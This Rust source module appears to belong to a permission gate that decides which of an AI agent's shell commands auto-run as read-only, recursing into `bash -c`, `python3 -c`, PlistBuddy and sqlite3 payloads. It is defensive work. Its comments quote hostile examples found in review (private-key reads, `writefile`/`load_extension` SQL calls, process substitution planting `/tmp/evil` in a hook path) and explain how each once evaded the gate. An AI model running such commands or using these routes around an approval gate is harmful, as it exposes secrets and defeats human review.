//! CONTAINER-ARGUMENT RECURSION — see through `bash -c '…'` / `python3 -c '…'`
//! instead of treating the payload as opaque.
//!
//! ── WHY THIS EXISTS (measured) ──────────────────────────────────
//!
//! Assisted mode — the mode every new customer runs in — carded 186 of 389 real
//! actions replayed from the a ten-day window (`gate_replay`, reviewer healthy).
//! Two shapes account for most of what this module fixes, and they are the same
//! defect wearing two hats.
//!
//!   * A GATE-GOVERNING PATH read through an interpreter. A command that merely
//!     READS a file under the safety-layer paths carded because the reading was
//!     done by an interpreter: `python3 -c "import json; print(json.load(open(p)))"`
//!     names a gate-governing path, and `segment_cannot_write_the_referenced_path`
//!     had no way to prove a `python3` segment is a read, so it carded. The live
//!     example is a real ask, whose own headline reads "Read-only check that the
//!     printer safety rule is wired in".
//!
//!   * A REMOTE payload. `remote_payload_is_mutating` judges a remote payload by
//!     its LEADING VERB, and `WRITE_LEADING_VERB` lists every interpreter
//!     (`bash`, `sh`, `python3`, `node`, …) because feeding an interpreter is
//!     running code the gate cannot see. When the gate CAN see the code — it is
//!     right there in the `-c` argument — that reasoning no longer holds, and a
//!     remote `ssh box 'python3 -c "…print the version…"'` carded a pure read.
//!
//! MEASURED EFFECT (389 actions, reviewer healthy, repaired corpus):
//! main assisted CARD 186 / full auto 178; this branch 175 / 167. 22 rows moved
//! toward less friction in the switched comparison, none the other way. The
//! branch's control arm cards 192 — six MORE than main — because the
//! assignment-in-scope hardening is deliberately not switchable.
//!
//! The fix is to RECURSE INTO THE CONTAINER ARGUMENT. A read-only command inside a
//! container is a read-only command. This mirrors the existing
//! `TransparentWrapper` machinery (`env`/`sudo`/`xargs`/`timeout` — resolve the
//! verb that actually runs) one level further out: those wrappers take their
//! payload from the FOLLOWING TOKENS, a container takes it from ONE QUOTED
//! ARGUMENT, and for a non-shell interpreter that argument is not even shell.
//!
//! ── THE SAFETY CONTRACT (every caller depends on it) ────────────────────────
//!
//! 1. THREE STATES, NEVER TWO. [`ContainerPayload`] separates "not a container"
//!    from "a container whose payload I could not locate". Collapsing them is how
//!    this fails open: `bash -s < script.sh` and `python3 -m http.server` are
//!    containers whose payload is NOT in the command string, and they must keep
//!    their present (carding) behaviour, never acquire a read verdict.
//! 2. ONE-DIRECTIONAL. [`container_is_read_only`] can only ever ADD a read
//!    verdict. Every caller uses it as an extra `||` arm; nothing that carded for
//!    another reason stops carding because of this module.
//! 3. DEPTH-BOUNDED, and exhausting the bound is NOT a read. `bash -c 'bash -c
//!    "bash -c …"'` terminates at [`MAX_CONTAINER_DEPTH`] with `false`.
//! 4. UNPARSEABLE IS NEVER SAFE. Every unknown interpreter flag, every unknown
//!    Python identifier, every construct this module does not model returns
//!    `false`, which means "the caller's existing behaviour", which means the card
//!    the customer gets today.
//!
//! The Python analysis is an ALLOWLIST, not a denylist, for the same reason. A
//! denylist of write APIs is unbounded (`os.remove`, `shutil.rmtree`,
//! `Path.write_text`, `ctypes`, `__import__('os').system`, …) and every miss is a
//! silent auto-approve of a write. An allowlist's misses are over-cards, which is
//! the direction this project is allowed to be wrong in.

use once_cell::sync::Lazy;
use regex::Regex;
use std::cell::Cell;

use super::command_rules::{is_read_only_pipeline, shell_tokens, shell_verb, shell_word};

/// How many nested containers to see through. Four is far beyond anything real
/// (`ssh host 'bash -c "python3 -c …"'` is three) and bounds the recursion that
/// runs through `is_read_only_pipeline` → `segment_is_read_only` → here.
const MAX_CONTAINER_DEPTH: u32 = 4;

thread_local! {
    /// Recursion depth for the container ↔ pipeline mutual recursion. A plain
    /// counter is enough: the classifier is called synchronously per action, and
    /// the guard resets on every unwind (see [`DepthGuard`]).
    static DEPTH: Cell<u32> = const { Cell::new(0) };
}

/// RAII depth counter. Decrements on drop so an early `return` inside the
/// recursive body cannot leak depth into the next classification on this thread.
struct DepthGuard;

impl DepthGuard {
    /// `None` when the bound is already reached — the caller must then answer
    /// `false` (not-a-read), never "safe".
    fn enter() -> Option<Self> {
        DEPTH.with(|d| {
            if d.get() >= MAX_CONTAINER_DEPTH {
                None
            } else {
                d.set(d.get() + 1);
                Some(DepthGuard)
            }
        })
    }
}

impl Drop for DepthGuard {
    fn drop(&mut self) {
        DEPTH.with(|d| d.set(d.get().saturating_sub(1)));
    }
}

/// Is container recursion switched on? Default YES; `OWLKA_CONTAINER_RECURSION=off`
/// switches it off.
///
/// TWO REASONS THIS EXISTS, and both matter.
///
/// (1) THE MEASUREMENT. A judge change is only believable with a before/after
/// number taken the SAME way, and the project has 31 self-inflicted defects
/// traceable to shipping a fix that was never falsifiable
/// (so: register the measurement first). Building two binaries from two source trees
/// and comparing them conflates the change with everything else that differs
/// between the trees. One binary, one corpus, one machine, one flag flipped is
/// the only comparison that isolates this change — so `gate_replay` runs the
/// corpus twice with the flag off and on.
///
/// (2) THE ESCAPE HATCH. If this recursion ever proves wrong on a customer's
/// Mac, the fix is one environment variable, not a release.
///
/// The switch is FAIL-SAFE BY CONSTRUCTION: off means "no container is ever
/// judged read-only", which is strictly MORE carding, never less. There is no
/// value of this variable that can auto-approve anything, so nothing can weaken
/// the gate by setting it.
///
/// SCOPE — it gates every RELAXATION this change added, not just the recursion:
/// the bare-`VAR=value` read is behind it too. If only part of the change were
/// switchable, the harness's "before" arm would silently contain the other part,
/// and the before/after number would attribute the whole improvement to the
/// recursion. A control arm that already carries some of the treatment is not a
/// control arm — measured: the first cut under-reported itself by 10 cards.
///
/// WHAT IT DELIBERATELY DOES NOT GATE: the assignment-in-scope HARDENING in
/// `references_path_in_write_context`. The switch's contract is "off means
/// stricter", and a safety fix behind it would make "off" less strict in one
/// respect. That hardening is unconditional, which is why this branch's control
/// arm cards six MORE than main rather than exactly matching it.
pub(crate) fn effect_keyed_reads_enabled() -> bool {
    recursion_enabled()
}

/// The env var is read ONCE. The replay harness flips arms through
/// [`set_for_measurement`] instead of `set_var`, because `set_var` is a data race
/// in Rust whenever any other thread exists — and `decide()` reaches the git
/// probes, which spawn both threads and subprocesses. The instrument every claim
/// in this change rests on must not itself be undefined behaviour.
static ENABLED: std::sync::OnceLock<bool> = std::sync::OnceLock::new();
static OVERRIDE: std::sync::atomic::AtomicI8 = std::sync::atomic::AtomicI8::new(-1);

fn recursion_enabled() -> bool {
    match OVERRIDE.load(std::sync::atomic::Ordering::Relaxed) {
        0 => return false,
        1 => return true,
        _ => {}
    }
    *ENABLED.get_or_init(|| {
        !matches!(
            std::env::var("OWLKA_CONTAINER_RECURSION")
                .unwrap_or_default()
                .trim()
                .to_ascii_lowercase()
                .as_str(),
            "off" | "0" | "false" | "no"
        )
    })
}

/// MEASUREMENT ONLY — flip the switch without touching the process environment.
///
/// Used by `gate_replay` to run the same corpus through the same binary twice.
/// It can only ever make the gate STRICTER (`false`) or restore the compiled
/// default (`true`), so there is no setting that loosens anything.
pub fn set_for_measurement(on: bool) {
    OVERRIDE.store(i8::from(on), std::sync::atomic::Ordering::Relaxed);
}

/// What a container hands to the thing it runs.
///
/// The three states are load-bearing — see the safety contract in the module
/// docs. `NotAContainer` and `Unresolvable` are BOTH "keep doing what you did
/// before"; they are distinct so the tests can tell a parse failure from a
/// non-container, and so a future reader cannot merge them by accident.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum ContainerPayload {
    /// Not a container invocation at all (`ls -l`, `bash script.sh`, `python3 app.py`).
    NotAContainer,
    /// A SHELL program string: `bash -c '<sh>'`, `sh -lc '<sh>'`, `zsh -c '<sh>'`.
    Shell(String),
    /// A PYTHON program string: `python3 -c '<py>'`.
    Python(String),
    /// A PlistBuddy command script: `PlistBuddy -c '<Print …>' file.plist`.
    PlistBuddy(String),
    /// An SQL script handed to `sqlite3 <db> '<SQL>'`.
    Sql(String),
    /// A container IS present and a payload IS implied, but the gate cannot say
    /// what it is: an unmodelled flag, a payload fed from stdin (`bash -s`), a
    /// module run (`python3 -m …`), a missing operand.
    Unresolvable,
}

/// Shell interpreters whose `-c` argument is a shell program.
const SHELL_INTERPRETERS: &[&str] = &["bash", "sh", "zsh", "dash", "ksh", "ash"];

/// Shell flags that carry no value and do not change WHERE the `-c` payload is.
/// Anything not listed makes the invocation [`ContainerPayload::Unresolvable`].
/// `-s` is deliberately absent: it reads the program from STDIN, which the gate
/// never sees.
const SHELL_VALUELESS_FLAGS: &[&str] = &[
    "-l", "-e", "-u", "-x", "-v", "-f", "-n", "-h", "-B", "-E", "-H", "-P", "-T", "--login",
    "--noprofile", "--norc", "--posix", "--restricted",
];

/// Python flags that carry no value and do not change where `-c` sits.
/// `--` is DELIBERATELY ABSENT: after it, Python treats the next argument as a
/// SCRIPT FILENAME, so `python3 -- -c 'print(1)'` runs a file called `-c`, not
/// the program. Modelling `--` as an inert flag made the parser claim a payload
/// the interpreter would never execute.
const PYTHON_VALUELESS_FLAGS: &[&str] = &[
    "-b", "-B", "-d", "-E", "-i", "-I", "-O", "-OO", "-q", "-s", "-S", "-u", "-v", "-x",
    "-P",
];

/// Python flags that consume the FOLLOWING token.
const PYTHON_FLAGS_WITH_ARG: &[&str] = &["-W", "-X", "--check-hash-based-pycs"];

/// Is this token a `python`/`python3`/`python3.12`/`pypy3` executable name?
fn is_python_verb(verb: &str) -> bool {
    static PY: Lazy<Regex> =
        Lazy::new(|| Regex::new(r"^(?:python|pypy)[0-9]*(?:\.[0-9]+)?$").unwrap());
    PY.is_match(verb)
}

/// Locate the program a container will run, WITHOUT judging it.
///
/// Deliberately separate from the judging so the parse and the verdict can be
/// tested apart: a mis-parse must be visible as `Unresolvable`, not hidden behind
/// a `false`.
pub(crate) fn container_payload(segment: &str) -> ContainerPayload {
    let seg = segment.trim();
    // PROCESS SUBSTITUTION RUNS A COMMAND, and it does not have to be inside the
    // `-c` argument to run. `bash -c 'cat f' <(cp /tmp/evil <a hook path>)` puts
    // the payload where the parser stops looking: the flag scan returns at `-c`,
    // and every later token was assumed to be an inert `$0`/`$1` positional.
    // `is_read_only_pipeline` guards `$(` and backticks but not `<(`. A segment
    // carrying either form is a container whose full effect the gate cannot see.
    if seg.contains("<(") || seg.contains(">(") {
        return ContainerPayload::Unresolvable;
    }
    let tokens = strip_redirections(&shell_tokens(seg));
    let Some(verb_raw) = tokens.first() else {
        return ContainerPayload::NotAContainer;
    };
    let verb = shell_verb(verb_raw);

    if SHELL_INTERPRETERS.contains(&verb.as_str()) {
        return shell_container_payload(&tokens[1..]);
    }
    if is_python_verb(&verb) {
        return python_container_payload(&tokens[1..]);
    }
    if verb == "PlistBuddy" {
        return plistbuddy_container_payload(&tokens[1..]);
    }
    if verb == "sqlite3" {
        return sqlite_container_payload(&tokens[1..]);
    }
    ContainerPayload::NotAContainer
}

/// Drop the SHELL REDIRECTION tokens from a token list, so the argument parsers
/// below count only the words the PROGRAM receives.
///
/// WHY THIS EXISTS (from a live card). `sqlite_container_payload` requires exactly two operands,
/// `<db>` and `<SQL>`. A trailing `2>&1` — which the shell consumes and never passes to `sqlite3` —
/// arrived as a THIRD operand, so
///
/// ```text
/// cd ~/.claude && sqlite3 asks-rust.sqlite3 "SELECT …" 2>&1
/// ```
///
/// parsed as `Unresolvable`, could not be proven read-only, fell back to
/// `sqlite3` being a `WRITE_LEADING_VERB` by executable NAME, and was carded
/// **T4 "arming or changing Owlka's owner break-glass override"**. The identical
/// command WITHOUT the `2>&1` classified T1 read-only. One byte of shell
/// punctuation, two completely different verdicts, on a pure `SELECT`.
///
/// WHY IT CANNOT OPEN A HOLE. A redirection that actually WRITES A FILE is
/// vetoed independently, on the RAW segment, by
/// `command_rules::has_output_redirect` — in `container_program_is_read_only`
/// (the entry point of every read-only answer this module gives) and again in
/// `remote_mutation_reason` before any payload is looked at. So removing these
/// tokens here changes only which payload the parser SEES; it never changes
/// whether a segment carrying a real redirect can be called a read. What it does
/// remove is the accident by which a benign fd-dup or `/dev/null` — both of which
/// `has_output_redirect` already classifies as benign — silently turned a
/// readable payload into an unreadable one.
///
/// Recognised forms, all the ordinary POSIX spellings:
/// `>`, `>>`, `<`, `N>`, `N>>`, `N<`, `&>`, `&>>` (target in the next token or
/// attached), and the fd-dup `>&N`, `N>&M`, `N>&-`.
fn strip_redirections(tokens: &[String]) -> Vec<String> {
    static REDIRECT_WITH_TARGET: Lazy<Regex> =
        Lazy::new(|| Regex::new(r"^(?:[0-9]*|&)(?:>>|>|<)$").unwrap());
    static REDIRECT_ATTACHED: Lazy<Regex> =
        Lazy::new(|| Regex::new(r"^(?:[0-9]*|&)(?:>>|>|<)\S+$").unwrap());
    let mut out: Vec<String> = Vec::new();
    let mut i = 0usize;
    while i < tokens.len() {
        let tok = tokens[i].as_str();
        // A quoted token is DATA, never an operator: `grep '>' f` redirects
        // nothing. `shell_tokens` keeps the quote characters, so this is decidable
        // without re-parsing.
        let quoted = tok.starts_with('\'') || tok.starts_with('"');
        if !quoted && REDIRECT_ATTACHED.is_match(tok) {
            i += 1; // `2>&1`, `2>/dev/null`, `>out.txt`
            continue;
        }
        if !quoted && REDIRECT_WITH_TARGET.is_match(tok) {
            i += 2; // the operator and its target word
            continue;
        }
        out.push(tokens[i].clone());
        i += 1;
    }
    out
}

/// `/usr/libexec/PlistBuddy -c '<command>' file.plist`.
///
/// PlistBuddy is the macOS plist editor. It is a WRITE tool by reputation and
/// `Set`/`Add`/`Delete`/`Merge`/`Import`/`Save` all rewrite the file — but the
/// overwhelmingly common use, and the one that kept carding read-only surveys,
/// is `-c 'Print :CFBundleShortVersionString'`, which prints one value.
/// Everything hangs on the `-c` argument, so it is a container.
fn plistbuddy_container_payload(rest: &[String]) -> ContainerPayload {
    let mut i = 0usize;
    let mut script: Option<String> = None;
    while i < rest.len() {
        let tok = shell_word(&rest[i]);
        if tok == "-c" {
            let Some(p) = rest.get(i + 1) else {
                return ContainerPayload::Unresolvable;
            };
            // Several `-c` scripts may be given; ALL of them must be reads, so
            // they are concatenated and judged together.
            let next = shell_word(p);
            script = Some(match script {
                // NUL-joined: it cannot occur inside a real argument, so the
                // judge sees exactly the command boundaries PlistBuddy sees.
                Some(prev) => format!("{prev}\u{0}{next}"),
                None => next,
            });
            i += 2;
            continue;
        }
        if tok == "-x" {
            i += 1; // XML output — a formatting flag, no payload effect
            continue;
        }
        if tok.starts_with('-') {
            return ContainerPayload::Unresolvable;
        }
        i += 1; // the plist file operand
    }
    match script {
        Some(s) => ContainerPayload::PlistBuddy(s),
        // No `-c` at all opens an INTERACTIVE editing session on the file, which
        // is not a read and is not something the gate can see.
        None => ContainerPayload::Unresolvable,
    }
}

/// `sqlite3 [flags] <db> '<SQL>'`.
///
/// The SQL is the payload. A `SELECT`-only script is a read of the database; an
/// `INSERT`/`UPDATE`/`DELETE`/`DROP`/`ATTACH` is not. The verb alone cannot tell
/// them apart, which is why `sqlite3` sits in the write tables and why a
/// read-only `SELECT` over the approvals database carded.
fn sqlite_container_payload(rest: &[String]) -> ContainerPayload {
    let mut i = 0usize;
    let mut operands: Vec<String> = Vec::new();
    while i < rest.len() {
        let tok = shell_word(&rest[i]);
        if tok.starts_with('-') {
            // Only the output-FORMATTING flags are modelled. `-init`, `-cmd` and
            // friends run extra SQL the gate would not be judging.
            const VALUELESS: &[&str] = &[
                "-batch", "-bail", "-csv", "-echo", "-header", "-noheader", "-html",
                "-line", "-list", "-json", "-markdown", "-box", "-table", "-quote",
                "-readonly", "-safe", "-interactive", "-column",
            ];
            const WITH_ARG: &[&str] = &["-separator", "-nullvalue", "-newline"];
            if VALUELESS.contains(&tok.as_str()) {
                i += 1;
                continue;
            }
            if WITH_ARG.contains(&tok.as_str()) {
                i += 2;
                continue;
            }
            return ContainerPayload::Unresolvable;
        }
        operands.push(tok);
        i += 1;
    }
    // <db> <sql>. With only a db and no SQL this is an interactive session whose
    // statements the gate never sees.
    match operands.len() {
        2 => ContainerPayload::Sql(operands.remove(1)),
        _ => ContainerPayload::Unresolvable,
    }
}

/// Is every PlistBuddy command in this script a `Print`?
///
/// Allowlist, and only one entry: `Print`. Every other PlistBuddy verb either
/// rewrites the plist or saves it.
/// ONE `-c` ARGUMENT IS ONE COMMAND. The first cut split on `;`, modelling a
/// syntax PlistBuddy does not have — harmlessly over-strict, but a parser that
/// describes a language incorrectly is a parser nobody can reason about later.
/// Multiple commands are given as multiple `-c` flags, which the caller joins
/// with `\u{0}` so they are judged separately here.
fn plistbuddy_script_is_read_only(script: &str) -> bool {
    let mut any = false;
    for cmd in script.split('\u{0}') {
        let cmd = cmd.trim();
        if cmd.is_empty() {
            continue;
        }
        any = true;
        let head = cmd.split_whitespace().next().unwrap_or("");
        if !head.eq_ignore_ascii_case("Print") {
            return false;
        }
    }
    any
}

/// Is every statement in this SQL script a read?
///
/// Allowlist over the leading keyword of each `;`-separated statement, plus the
/// read-only dot-commands. A bare `PRAGMA x` reports a setting; `PRAGMA x = y`
/// CHANGES it, so an `=` anywhere in a pragma statement disqualifies it. `ATTACH`
/// is absent deliberately — it opens a second database the rest of the script
/// could then write.
///
/// ── A `SELECT` IS ONLY A READ IF ITS EXPRESSIONS ARE ───────────
///
/// The first cut allowlisted the leading keyword and then denied a list of
/// mutating KEYWORDS. Adversarial review broke it twice over:
///
///   * the sqlite3 CLI ships FUNCTIONS that write and execute, and they are
///     callable from inside an ordinary `SELECT`, where no keyword check can see
///     them. `SELECT writefile('<any path>', 'pwn')` writes a file;
///     `SELECT load_extension('/tmp/evil.dylib')` loads native code;
///     `SELECT readfile('<a private key>')` reads any file. All three were
///     judged read-only.
///   * the keyword denylist matched on substrings with a hard-coded trailing
///     space, so a newline, a tab or a comment after the keyword walked past it:
///     `WITH t AS (SELECT 1)\nDELETE\nFROM asks`.
///
/// So the statement text is now NORMALISED first (comments stripped, whitespace
/// collapsed), the keyword check uses word boundaries, and a FUNCTION denylist
/// is applied to every statement. A function denylist inside an allowlist is a
/// compromise and worth naming as one: SQL's function namespace is open, so the
/// honest mitigation is that these are the only sqlite3-CLI functions that reach
/// outside the database, and a new one arriving is a re-review trigger.
/// The sqlite3-CLI dot-commands that only REPORT. Module-level and shared by
/// both directions — `sql_script_is_read_only` requires a dot-command to be on
/// this list, `sql_script_plainly_writes` treats anything off it as a write — so
/// the two can never disagree about a dot-command.
const READ_DOT_COMMANDS: &[&str] = &[
    ".schema", ".tables", ".databases", ".headers", ".mode", ".dump", ".indexes",
    ".fullschema", ".show", ".separator", ".nullvalue", ".width", ".print",
];

fn sql_script_is_read_only(sql: &str) -> bool {
    const READ_KEYWORDS: &[&str] = &["select", "explain", "with", "values"];
    /// sqlite3-CLI functions that touch the filesystem, load code, or edit rows.
    /// Any of these anywhere in the script disqualifies it, whatever the keyword.
    const DANGEROUS_SQL_FUNCTIONS: &[&str] = &[
        "writefile", "readfile", "edit", "load_extension", "fts3_tokenizer",
        "zipfile", "sqlite_dbpage", "lsmode", "fileio",
    ];
    let lowered_all = strip_sql_comments(sql).to_ascii_lowercase();
    for f in DANGEROUS_SQL_FUNCTIONS {
        if lowered_all.contains(f) {
            return false;
        }
    }
    let mut any = false;
    for stmt in strip_sql_comments(sql).split(';') {
        let stmt = stmt.trim();
        if stmt.is_empty() {
            continue;
        }
        any = true;
        let head = stmt.split_whitespace().next().unwrap_or("").to_ascii_lowercase();
        if head.starts_with('.') {
            if !READ_DOT_COMMANDS.contains(&head.as_str()) {
                return false;
            }
            continue;
        }
        if head == "pragma" {
            // AN ALLOWLIST OF NAMES, NOT A SYNTAX HEURISTIC.
            //
            // The first cut asked "does it contain `=` or `(`?" and called
            // everything else a report form. That is not decidable syntactically:
            // `PRAGMA wal_checkpoint`, `PRAGMA incremental_vacuum` and
            // `PRAGMA optimize` take no argument at all and MUTATE — a
            // checkpoint writes the database and WAL, incremental_vacuum
            // rewrites the file, optimize runs maintenance and updates stats.
            // Measured: all three returned read-only under the syntax rule.
            //
            // So the pragma NAME must be on a list of pragmas that only report,
            // and it must still carry no argument (a listed name with `=` or
            // `(...)` is the SET form of that same pragma). An unlisted name is
            // refused, which is the fail-safe direction and means a pragma this
            // file has never heard of cards rather than passing.
            // `=` is ALWAYS the SET form and is always refused.
            if stmt.contains('=') {
                return false;
            }
            let raw = stmt
                .split_whitespace()
                .nth(1)
                .unwrap_or("")
                .split('.')
                .next_back()
                .unwrap_or("")
                .to_ascii_lowercase();
            // `table_info(t)` — strip the argument to get the pragma NAME.
            let name = raw.split('(').next().unwrap_or("").to_string();
            if !READ_ONLY_PRAGMAS.contains(&name.as_str()) {
                return false;
            }
            // ── THE TABLE-VALUED PRAGMAS TAKE AN ARGUMENT AND ONLY REPORT ─────
            //
            // `(` used to refuse unconditionally, on the reasoning that a listed
            // name with `(...)` is the SET form of that same pragma. That is true
            // of the settable ones and FALSE of the table-valued ones: there is
            // no `PRAGMA table_info = x`, and `PRAGMA table_info(t)` is a pure
            // report — it is how you list a table's columns. So the argument form
            // is admitted for a CLOSED LIST of pragmas that only report, and
            // refused for every other name, which is the fail-safe direction.
            if stmt.contains('(') && !REPORTING_PRAGMAS_WITH_ARG.contains(&name.as_str()) {
                return false;
            }
            continue;
        }
        if !READ_KEYWORDS.contains(&head.as_str()) {
            return false;
        }
        // A `WITH … SELECT` is a read; a `WITH … INSERT` is not, and neither is a
        // `SELECT` that carries a writing sub-statement. Matched on WORD
        // BOUNDARIES over the comment-stripped text, so a newline, a tab or a
        // `/*…*/` between the keyword and its object cannot walk past the check.
        if MUTATING_SQL_KEYWORD.is_match(&stmt.to_ascii_lowercase()) {
            return false;
        }
    }
    any
}

/// A mutating SQL keyword as a WHOLE WORD. Word boundaries, not trailing spaces.
/// Pragmas that only REPORT. Anything not on this list is refused.
///
/// Deliberately excluded even though they take no argument:
/// `wal_checkpoint`, `incremental_vacuum`, `optimize`, `shrink_memory`,
/// `integrity_check`/`quick_check` (they can rebuild indices), `foreign_key_check`
/// (reads but is commonly paired with repair), `vacuum`. Before adding a name,
/// check the sqlite docs for whether the bare form has a side effect — several do.
const READ_ONLY_PRAGMAS: &[&str] = &[
    "journal_mode", "synchronous", "cache_size", "page_size", "page_count",
    "max_page_count", "auto_vacuum", "user_version", "application_id",
    "schema_version", "encoding", "temp_store", "locking_mode", "busy_timeout",
    "foreign_keys", "recursive_triggers", "legacy_file_format", "read_uncommitted",
    "table_info", "table_xinfo", "index_list", "index_info", "index_xinfo",
    "foreign_key_list", "database_list", "collation_list", "compile_options",
    "function_list", "module_list", "pragma_list", "freelist_count",
    "data_version", "journal_size_limit", "mmap_size", "secure_delete",
    "case_sensitive_like", "defer_foreign_keys", "ignore_check_constraints",
    "reverse_unordered_selects", "cell_size_check", "cache_spill",
    "checkpoint_fullfsync", "fullfsync", "query_only", "trusted_schema",
];

/// The TABLE-VALUED pragmas: they take an argument in parentheses and only
/// REPORT. Every one is a member of [`READ_ONLY_PRAGMAS`] too — this list only
/// says which of those may additionally carry `(...)`.
///
/// Deliberately NOT here: every settable pragma. `PRAGMA journal_mode = WAL`
/// writes, and `=` is refused for all names before this list is consulted, so a
/// settable pragma can never reach it. Nothing with a side effect is listed;
/// each of these is a plain catalogue query.
const REPORTING_PRAGMAS_WITH_ARG: &[&str] = &[
    "table_info", "table_xinfo", "index_info", "index_list", "index_xinfo",
    "foreign_key_list",
];

static MUTATING_SQL_KEYWORD: Lazy<Regex> = Lazy::new(|| {
    Regex::new(
        r"\b(?:insert|update|delete|drop|create|alter|replace|attach|detach|vacuum|reindex|truncate|begin|commit|rollback|savepoint|analyze)\b",
    )
    .unwrap()
});

/// Remove `--` line comments and `/* … */` block comments, replacing each with a
/// single space so tokens on either side cannot be glued together.
fn strip_sql_comments(sql: &str) -> String {
    let b: Vec<char> = sql.chars().collect();
    let mut out = String::with_capacity(sql.len());
    let mut i = 0usize;
    while i < b.len() {
        if b[i] == '-' && i + 1 < b.len() && b[i + 1] == '-' {
            while i < b.len() && b[i] != '\n' {
                i += 1;
            }
            out.push(' ');
            continue;
        }
        if b[i] == '/' && i + 1 < b.len() && b[i + 1] == '*' {
            i += 2;
            while i + 1 < b.len() && !(b[i] == '*' && b[i + 1] == '/') {
                i += 1;
            }
            i = (i + 2).min(b.len());
            out.push(' ');
            continue;
        }
        out.push(b[i]);
        i += 1;
    }
    out
}

/// `bash -c '<program>'` and its spellings. The `c` may be bundled into a short
/// cluster (`sh -lc`, `bash -ec`), which is the common form in real commands.
fn shell_container_payload(rest: &[String]) -> ContainerPayload {
    let mut i = 0usize;
    while i < rest.len() {
        let tok = shell_word(&rest[i]);
        if tok == "-c" {
            // The program is the NEXT token. Extra tokens after it are `$0`/`$1…`
            // positional parameters, which cannot change what the program does.
            return match rest.get(i + 1) {
                Some(p) => ContainerPayload::Shell(shell_word(p)),
                None => ContainerPayload::Unresolvable,
            };
        }
        if let Some(cluster) = tok.strip_prefix('-') {
            if tok == "--" {
                // Everything after `--` is an operand, so there is no `-c`: this is
                // `bash -- script.sh`, an opaque script run.
                return ContainerPayload::NotAContainer;
            }
            if cluster.is_empty() || tok.starts_with("--") {
                if SHELL_VALUELESS_FLAGS.contains(&tok.as_str()) {
                    i += 1;
                    continue;
                }
                return ContainerPayload::Unresolvable;
            }
            // A SHORT CLUSTER (`-lc`, `-ec`, `-x`). Every letter must be a known
            // valueless flag, except a trailing `c` which introduces the payload.
            // An unknown letter is Unresolvable: `-o pipefail` consumes the next
            // token, and mis-modelling that would point at the wrong payload.
            let mut chars = cluster.chars().peekable();
            let mut consumed_c = false;
            while let Some(ch) = chars.next() {
                if ch == 'c' {
                    consumed_c = true;
                    // Anything after the `c` in the same cluster (`bash -cx`) is
                    // still a flag cluster in bash, but the payload is the next
                    // token either way. Require the rest to be known flags.
                    for tail in chars.by_ref() {
                        if !SHELL_VALUELESS_FLAGS.contains(&format!("-{tail}").as_str()) {
                            return ContainerPayload::Unresolvable;
                        }
                    }
                    break;
                }
                if !SHELL_VALUELESS_FLAGS.contains(&format!("-{ch}").as_str()) {
                    return ContainerPayload::Unresolvable;
                }
            }
            if consumed_c {
                return match rest.get(i + 1) {
                    Some(p) => ContainerPayload::Shell(shell_word(p)),
                    None => ContainerPayload::Unresolvable,
                };
            }
            i += 1;
            continue;
        }
        // A bare operand before any `-c`: `bash script.sh`. The program lives in a
        // FILE the gate is not reading, so this is not a container — it keeps
        // whatever behaviour it has today.
        return ContainerPayload::NotAContainer;
    }
    // Flags only, no `-c` and no operand: an interactive shell. Not a container.
    ContainerPayload::NotAContainer
}

/// `python3 -c '<program>'`.
fn python_container_payload(rest: &[String]) -> ContainerPayload {
    let mut i = 0usize;
    while i < rest.len() {
        let tok = shell_word(&rest[i]);
        if tok == "-c" {
            return match rest.get(i + 1) {
                Some(p) => ContainerPayload::Python(shell_word(p)),
                None => ContainerPayload::Unresolvable,
            };
        }
        if tok == "-m" {
            // Running a module (`python3 -m http.server`) executes code the gate
            // cannot see. Unknown, never safe.
            //
            // ── `json.tool` WAS CONSIDERED AND REFUSED ──────────
            //
            // It arrived on a list of four ssh read-misclassifications with
            // `crontab -l` and `launchctl asuser … getenv`, from a live card
            // headed "Read pairing codes on the test Mac"
            // (`cat pair_codes.json | python3 -m json.tool`). It does NOT belong
            // with them: those three are unambiguous reads and `json.tool`
            // GENUINELY WRITES. From its own `--help`:
            //
            //     positional arguments:
            //       infile    a JSON file to be validated or pretty-printed
            //       outfile   write the output of infile to outfile
            //
            // So `python3 -m json.tool in.json out.json` clobbers `out.json`.
            // Admitting it would mean counting POSITIONALS, which means modelling
            // this one module's own flags (`--indent N` takes a value, the rest
            // do not) -- a per-module argument parser on the path that decides
            // whether a command auto-runs, for ONE card in thirty days.
            //
            // The rule above is right and stays: running a module is running code
            // the gate cannot see. There is also no capability lost -- the same
            // pretty-print as `python3 -c` already classifies as a read, because
            // the program is then visible in the command.
            //
            // Pinned by `a_module_run_is_never_a_read`, so this is a decision
            // someone has to argue with rather than one they can quietly reverse.
            return ContainerPayload::Unresolvable;
        }
        if tok == "--" {
            // Everything after `--` is a script filename, not a flag. There is no
            // in-command program to judge.
            return ContainerPayload::NotAContainer;
        }
        if tok.starts_with('-') {
            if PYTHON_FLAGS_WITH_ARG.contains(&tok.as_str()) {
                i += 2;
                continue;
            }
            if PYTHON_VALUELESS_FLAGS.contains(&tok.as_str()) {
                i += 1;
                continue;
            }
            return ContainerPayload::Unresolvable;
        }
        // A script path: `python3 build.py`. Not a container — the program is in a
        // file, unchanged behaviour.
        return ContainerPayload::NotAContainer;
    }
    ContainerPayload::NotAContainer
}

/// TRUE only when this segment is a container whose payload is PROVABLY read-only.
///
/// The one-directional rule: callers use this as an extra `||` arm, so a `false`
/// here is exactly the behaviour they had before this module existed.
pub(crate) fn container_is_read_only(segment: &str) -> bool {
    if !recursion_enabled() {
        return false;
    }
    // A READ OF A SECRET IS NOT A SAFE READ (found by an independent reviewer and confirmed by
    // execution).
    //
    // `SENSITIVE_REF` is consulted on five branches in `classifier.rs`, but NOT
    // on the read-only-*pipeline* branch that container recursion feeds. So
    // `python3 -c "print(open('~/.ssh/id_ed25519').read())"` was a provable read
    // by this module's own rules and rode the pipeline branch to T1 — auto-run,
    // no reviewer, no card, private key on stdout.
    //
    // SCOPE, stated honestly: this restores PARITY WITH MAIN, it does not close
    // the hole. Measured on main, `cat ~/.ssh/id_ed25519` also allows with no
    // card — it reaches stage 2 and is waved through by the no-danger-signal
    // short-circuit, which is a separate defect in `has_danger_signal` owned
    // elsewhere. What this guard prevents is container recursion making that
    // worse by skipping stage 2 altogether, which would leave this the one
    // secret-read still slipping after that fix lands.
    if crate::classifier::command_rules::SENSITIVE_REF.is_match(segment) {
        return false;
    }
    container_program_is_read_only(segment)
}

/// TRUE only when this segment is a container whose INLINE PROGRAM is provably
/// read-only — the same body as [`container_is_read_only`] WITHOUT the
/// `SENSITIVE_REF` veto.
///
/// WHY THE SPLIT EXISTS, and why the veto must not travel with it.
